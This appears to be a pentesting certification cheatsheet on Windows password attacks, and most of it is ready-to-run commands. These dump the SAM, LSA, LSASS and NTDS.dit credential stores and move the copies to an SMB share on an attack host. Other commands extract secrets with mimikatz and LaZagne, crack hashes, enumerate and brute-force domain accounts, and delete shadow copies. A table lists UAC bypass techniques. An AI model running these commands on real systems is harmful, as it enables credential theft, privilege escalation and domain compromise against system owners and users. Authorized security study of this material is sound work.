---
module: Password Attacks
category: cheatsheet
os: [windows]
tags:
  - cpts
  - password-attacks
  - windows
  - credential-hunting
  - sam
  - lsa
  - lsass
  - ntds
  - dpapi
---

# Windows Password Attacks Cheatsheet

Reference for dumping and cracking Windows credentials (SAM/LSA/LSASS/NTDS), extracting DPAPI and Credential Manager secrets, and hunting credentials on Windows hosts and Active Directory.

**Related:** [[Password Cracking Cheatsheet|Password Cracking Cheatsheet]] · [[Pass-the-Hash (PtH), Pass-the-Ticket (PtT) & Pass-the-Certificate (PtC) — Cheat Sheet]] · [[Network Services — Password Attacks Cheatsheet]] · [[Extracting Passwords From The Network]] · [[Linux — Password Attacks Cheatsheet]] · [[Password Attacks - Assessment Cheatsheet|Password Attacks - Assessment Cheatsheet]]

## Registry Hives

| Registry Hive | Description |
| --- | --- |
| `HKLM\SAM` | Contains password hashes for local user accounts. These hashes can be extracted and cracked to reveal plaintext passwords. |
| `HKLM\SYSTEM` | Stores the system boot key, which is used to encrypt the SAM database. This key is required to decrypt the hashes. |
| `HKLM\SECURITY` | Contains sensitive information used by the Local Security Authority (LSA), including cached domain credentials (DCC2), cleartext passwords, DPAPI keys, and more. |

### Using reg.exe to Copy Registry Hives

By launching `cmd.exe` with administrative privileges, we can use `reg.exe` to save copies of the registry hives. Run the following commands:

```powershell
C:\WINDOWS\system32> reg.exe save hklm\sam C:\sam.save
C:\WINDOWS\system32> reg.exe save hklm\system C:\system.save
C:\WINDOWS\system32> reg.exe save hklm\security C:\security.save
```

### Creating a Share with smbserver

```bash
sudo python3 /usr/share/doc/python3-impacket/examples/smbserver.py -smb2support CompData <LOCAL_FOLDER>
```

### Moving Hive Copies to Share

```powershell
move sam.save \\<ATTACK_HOST_IP>\CompData
move security.save \\<ATTACK_HOST_IP>\CompData
move system.save \\<ATTACK_HOST_IP>\CompData
```

## Dumping Hashes with secretsdump

```bash
python3 /usr/share/doc/python3-impacket/examples/secretsdump.py -sam sam.save -security security.save -system system.save LOCAL
```

## Cracking Hashes with Hashcat

See [[Password Cracking Cheatsheet|Password Cracking Cheatsheet]] for hash identification and additional Hashcat/John modes.

### Running Hashcat Against NT Hashes

```bash
sudo hashcat -m 1000 hashestocrack.txt /usr/share/wordlists/rockyou.txt
```

### DCC2 Hashes

```bash
hashcat -m 2100 '$DCC2$10240#administrator#23d97555681813db79b2ade4b4a6ff25' /usr/share/wordlists/rockyou.txt
```

## DPAPI

Below are just a few examples of applications that use DPAPI and how they use it:

| Applications | Use of DPAPI |
| --- | --- |
| `Internet Explorer` | Password form auto-completion data (username and password for saved sites). |
| `Google Chrome` | Password form auto-completion data (username and password for saved sites). |
| `Outlook` | Passwords for email accounts. |
| `Remote Desktop Connection` | Saved credentials for connections to remote machines. |
| `Credential Manager` | Saved credentials for accessing shared resources, joining Wireless networks, VPNs and more. |

DPAPI encrypted credentials can be decrypted manually with tools like Impacket's [dpapi](https://github.com/fortra/impacket/blob/master/examples/dpapi.py), [mimikatz](https://github.com/gentilkiwi/mimikatz), or remotely with [DonPAPI](https://github.com/login-securite/DonPAPI).

```powershell
.\mimikatz.exe "dpapi::chrome /in:\"C:\Users\bob\AppData\Local\Google\Chrome\User Data\Default\Login Data\" /unprotect" "exit"
```

## Remote Dumping & LSA Secrets Considerations

For authenticated remote service access and password spraying options, see [[Network Services — Password Attacks Cheatsheet]]. For PtH/PtT reuse of recovered material, see [[Pass-the-Hash (PtH), Pass-the-Ticket (PtT) & Pass-the-Certificate (PtC) — Cheat Sheet]].

### Dumping LSA Secrets Remotely

```bash
netexec smb <TARGET_IP> --local-auth -u <USERNAME> -p <PASSWORD> --lsa
```

### Dumping SAM Remotely

```bash
netexec smb <TARGET_IP> --local-auth -u <USERNAME> -p <PASSWORD> --sam
```

## Dumping LSASS Process Memory

### Task Manager Method

With access to an interactive graphical session on the target, we can use task manager to create a memory dump. This requires us to:

1. Open `Task Manager`
2. Select the `Processes` tab
3. Find and right click the `Local Security Authority Process`
4. Select `Create dump file`

### Rundll32.exe & Comsvcs.dll Method

Finding LSASS's PID:

```cmd
tasklist /svc
```

```powershell
Get-Process lsass
```

Creating the dump with an elevated PowerShell session:

```powershell
rundll32 C:\windows\system32\comsvcs.dll, MiniDump 672 C:\lsass.dmp full
```

- Most modern AV tools recognize this as malicious activity and prevent the command from executing

## Using Pypykatz to Extract Credentials

[Pypykatz](https://github.com/skelsec/pypykatz) can parse LSASS minidumps offline to extract credentials.

### Running Pypykatz

```bash
pypykatz lsa minidump /home/peter/Documents/lsass.dmp
```

## Windows Vault and Credential Manager

### Vault & Credential Folders

- `%UserProfile%\AppData\Local\Microsoft\Vault\`
- `%UserProfile%\AppData\Local\Microsoft\Credentials\`
- `%UserProfile%\AppData\Roaming\Microsoft\Vault\`
- `%ProgramData%\Microsoft\Vault\`
- `%SystemRoot%\System32\config\systemprofile\AppData\Roaming\Microsoft\Vault\`

Each vault folder contains a `Policy.vpol` file with AES keys (AES-128 or AES-256) that is protected by DPAPI. These AES keys are used to encrypt the credentials. Newer versions of Windows make use of `Credential Guard` to further protect the DPAPI master keys by storing them in secured memory enclaves ([Virtualization-based Security](https://learn.microsoft.com/en-us/windows-hardware/design/device-experiences/oem-vbs)).

### Vault Types

| Name | Description |
| --- | --- |
| Web Credentials | Credentials associated with websites and online accounts. This locker is used by Internet Explorer and legacy versions of Microsoft Edge. |
| Windows Credentials | Used to store login tokens for various services such as OneDrive, and credentials related to domain users, local network resources, services, and shared directories |

### Enumeration & Extraction Commands

**Export Windows Vaults to `.crd` files (GUI / Control Panel):**

```powershell
rundll32 keymgr.dll,KRShowKeyMgr
```

**Enumerate stored credentials via CLI:**

```powershell
cmdkey /list
```

**Impersonate/reuse a saved credential:**

```powershell
runas /savecred /user:<USERNAME> cmd
```

### Extracting Credentials with Mimikatz

Requires High integrity / `SeDebugPrivilege`:

```powershell
mimikatz # privilege::debug
mimikatz # sekurlsa::credman
mimikatz # vault::cred
```

Non-interactive:

```powershell
$results = .\mimikatz.exe privilege::debug sekurlsa::credman vault::cred exit
```

## UAC Bypass Categories (Medium to High Integrity)

User Account Control (UAC) is a Windows security feature that keeps apps running with standard user permissions until you explicitly approve administrator-level changes. Even if you're signed in as an administrator, apps start with standard permissions and must request elevation to make system-wide changes.

When running as a local administrator in a Medium-integrity process, UAC bypasses abuse auto-elevated Windows binaries, handlers, or COM interfaces to spawn High-integrity processes without a consent prompt.

| **Category** | **Classic Examples** | **How It Works** | **GUI vs. Scriptable** |
| --- | --- | --- | --- |
| **1. GUI "Escape" / Launcher Abuse** | `msconfig.exe`, `mmc.exe`, `taskmgr.exe`, `perfmon.exe`, `resmon.exe`, `compmgmt.msc` | An auto-elevated administrative UI opens, and the user uses a built-in menu, "Run new task" dialog, help link, or **File → Open** dialog to launch `cmd.exe` or `powershell.exe` as a child process. | **GUI-only** (requires an interactive desktop session) |
| **2. Registry / Shell Handler Hijacking** | `fodhelper.exe`, `computerdefaults.exe`, `eventvwr.exe`, `sdclt.exe`, `wsreset.exe` | Before launching an auto-elevated binary, the attacker creates a user-writable `HKCU\Software\Classes\...` registry key (e.g., `ms-settings\shell\open\command`). When the elevated binary looks up how to open a settings page or file type, it reads the attacker's `HKCU` entry first and runs their command at High integrity. | **Fully scriptable** (silent, command-line/malware favorite) |
| **3. Environment Variable / Scheduled Task Abuse** | `SilentCleanup` (Disk Cleanup), `slui.exe`, `cor_profiler` | Certain built-in scheduled tasks or auto-elevating executables rely on user-modifiable environment variables like `%WINDIR%`. Changing `HKCU\Environment\windir` to point to a custom command (e.g., `cmd /k ... REM`) tricks the task into running the command when triggered. | **Fully scriptable** |
| **4. Elevated COM Interface & DLL Hijacking** | `ICMLuaUtil` (CMSTP), `IFileOperation`, Mocked Trusted Directories (`C:\Windows \System32`) | Programs instantiate an auto-elevated Windows COM object directly in memory or trick an auto-elevated binary into loading a malicious DLL from a user-writable path (such as a folder with a trailing space or `SxS` directory). | **Code/binary execution** (heavily used by ransomware & RATs) |

## Dictionary Attacks Against AD Accounts Using NetExec

### Creating a Custom List of Usernames

We can manually create our list(s) or use an `automated list generator` such as the Ruby-based tool [Username Anarchy](https://github.com/urbanadventurer/username-anarchy) to convert a list of real names into common username formats.

```bash
./username-anarchy -i names.txt
```

### Getting Domain Name Using RootDSE

We may use an Anonymous LDAP RootDSE Query to get a domain's Distinguished Name (DN), functional level, and supported authentication methods. It works because Active Directory publishes a public, unauthenticated metadata record at the root of its LDAP directory (called the RootDSE—Root Directory Server Entry) so clients can discover how to connect and authenticate before logging in.

```bash
ldapsearch -x -H ldap://<DC_IP> -s base -b "" namingContexts
```

### Enumerating Valid Usernames with Kerbrute

[Kerbrute](https://github.com/ropnop/kerbrute) can be used for brute-forcing, password spraying and username enumeration.

```bash
./kerbrute_linux_amd64 userenum --dc <DOMAIN_CONTROLLER_IP> --domain <DOMAIN_NAME> names.txt
```

- This generates a Windows event ID [4768](https://www.ultimatewindowssecurity.com/securitylog/encyclopedia/event.aspx?eventID=4768) if Kerberos logging is enabled.

### Launching a Brute-Force Attack with NetExec

```bash
netexec smb <TARGET_IP> -u <USERNAME> -p /usr/share/wordlists/fasttrack.txt
```

## Capturing NTDS.dit

`NT Directory Services` (`NTDS`) is the directory service used with AD to find & organize network resources. The `NTDS.dit` file is stored at `%systemroot%/ntds` on the domain controllers in a [forest](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/plan/using-the-organizational-domain-forest-model). The `.dit` stands for [directory information tree](https://docs.oracle.com/cd/E19901-01/817-7607/dit.html).

### Connecting to a DC with Evil-WinRM

```powershell
evil-winrm -i <IP_ADDRESS> -u <USERNAME> -p <PASSWORD>
```

### Checking Local Group Membership

```powershell
net localgroup
```

### Checking User Account Privileges Including Domain

```powershell
net user <USERNAME>
```

### Creating Shadow Copy of C:

We can use `vssadmin` to create a [Volume Shadow Copy](https://docs.microsoft.com/en-us/windows-server/storage/file-server/volume-shadow-copy-service) (`VSS`) of the `C:` drive or whatever volume the admin chose when initially installing AD. It is very likely that NTDS will be stored on `C:` as that is the default location selected at install, but it is possible to change the location.

```powershell
vssadmin CREATE SHADOW /For=C:
```

### Copying NTDS.dit from the VSS

We can then copy the `NTDS.dit` file from the volume shadow copy of `C:` onto another location on the drive to prepare to move NTDS.dit to our attack host.

```powershell
cmd.exe /c copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\NTDS\NTDS.dit c:\NTDS\NTDS.dit
```

- As was the case with `SAM`, the hashes stored in `NTDS.dit` are encrypted with a key stored in `SYSTEM`. In order to successfully extract the hashes, one must download both files.

### Transferring NTDS.dit to Attack Host

```powershell
cmd.exe /c move C:\NTDS\NTDS.dit \\<ATTACK_HOST_IP>\CompData
```

### Extracting Hashes from NTDS.dit

```bash
impacket-secretsdump -ntds NTDS.dit -system system.save LOCAL
```

### A Faster Method: Using NetExec to Capture NTDS.dit

Alternatively, we may benefit from using NetExec to accomplish the same steps shown above, all with one command. This command allows us to utilize VSS to quickly capture and dump the contents of the NTDS.dit file conveniently within our terminal session.

```bash
netexec smb <IP_ADDRESS> -u <USERNAME> -p <PASSWORD> -M ntdsutil
```

## Credential Hunting in Windows

For network-share credential hunting (Snaffler/PowerHuntShares/MANSPIDER/NetExec spidering), see [[Extracting Passwords From The Network]].

### Search Tools

#### LaZagne

[LaZagne](https://github.com/AlessandroZ/LaZagne) is made up of `modules` which each target different software when looking for passwords. Some of the common modules are described in the table below:

| Module | Description |
| --- | --- |
| browsers | Extracts passwords from various browsers including Chromium, Firefox, Microsoft Edge, and Opera |
| chats | Extracts passwords from various chat applications including Skype |
| mails | Searches through mailboxes for passwords including Outlook and Thunderbird |
| memory | Dumps passwords from memory, targeting KeePass and LSASS |
| sysadmin | Extracts passwords from the configuration files of various sysadmin tools like OpenVPN and WinSCP |
| windows | Extracts Windows-specific credentials targeting LSA secrets, Credential Manager, and more |
| wifi | Dumps WiFi credentials |

**Run all modules:**

```powershell
start LaZagne.exe all
```

#### findstr

We can also use [findstr](https://docs.microsoft.com/en-us/windows-server/administration/windows-commands/findstr) to search from patterns across many types of files. Keeping in mind common key terms, we can use variations of this command to discover credentials on a Windows target:

```powershell
findstr /SIM /C:"password" *.txt *.ini *.cfg *.config *.xml *.git *.ps1 *.yml
```

Here are some other places we should keep in mind when credential hunting:

- Passwords in Group Policy in the SYSVOL share
- Passwords in scripts in the SYSVOL share
- Password in scripts on IT shares
- Passwords in `web.config` files on dev machines and IT shares
- Password in `unattend.xml`
- Passwords in the AD user or computer description fields
- KeePass databases (if we are able to guess or crack the master password)
- Found on user systems and shares
- Files with names like `pass.txt`, `passwords.docx`, `passwords.xlsx` found on user systems, shares, and [Sharepoint](https://www.microsoft.com/en-us/microsoft-365/sharepoint/collaboration)

## Verification & Cleanup

- **Verify hive/dump collection:** Confirm exported files exist and are non-zero before exfiltration (`dir C:\sam.save C:\system.save C:\security.save`, `ls -lh *.save lsass.dmp NTDS.dit`).
- **Verify extracted hashes/credentials:** Validate parsing output before cracking or reuse (e.g., `impacket-secretsdump ... LOCAL` completes, `pypykatz` parses the dump, `hashcat --show` confirms cracked values).
- **Verify access context:** Confirm privilege level before/after actions:

```powershell
whoami /all
net localgroup administrators
```

- **Cleanup target artifacts:** Remove hive copies, dumps, and temporary NTDS copies after transfer:

```powershell
del C:\sam.save C:\system.save C:\security.save C:\lsass.dmp C:\NTDS\NTDS.dit
vssadmin list shadows
vssadmin delete shadows /Shadow=<SHADOW_ID> /Quiet
```

- **Cleanup attack host artifacts:** Remove copied hives/dumps/hashes and stop temporary SMB shares:

```bash
rm -f sam.save system.save security.save lsass.dmp NTDS.dit *.hash *.cracked
```

> [!warning]
> Only delete shadow copies, dumps, and files you created during the authorized assessment, and confirm the shadow ID before deletion.

## References

- [Impacket dpapi.py](https://github.com/fortra/impacket/blob/master/examples/dpapi.py)
- [Mimikatz](https://github.com/gentilkiwi/mimikatz)
- [DonPAPI](https://github.com/login-securite/DonPAPI)
- [Pypykatz](https://github.com/skelsec/pypykatz)
- [LaZagne](https://github.com/AlessandroZ/LaZagne)
- [Kerbrute](https://github.com/ropnop/kerbrute)
- [Username Anarchy](https://github.com/urbanadventurer/username-anarchy)
- [findstr Documentation](https://docs.microsoft.com/en-us/windows-server/administration/windows-commands/findstr)
- [Volume Shadow Copy Service](https://docs.microsoft.com/en-us/windows-server/storage/file-server/volume-shadow-copy-service)
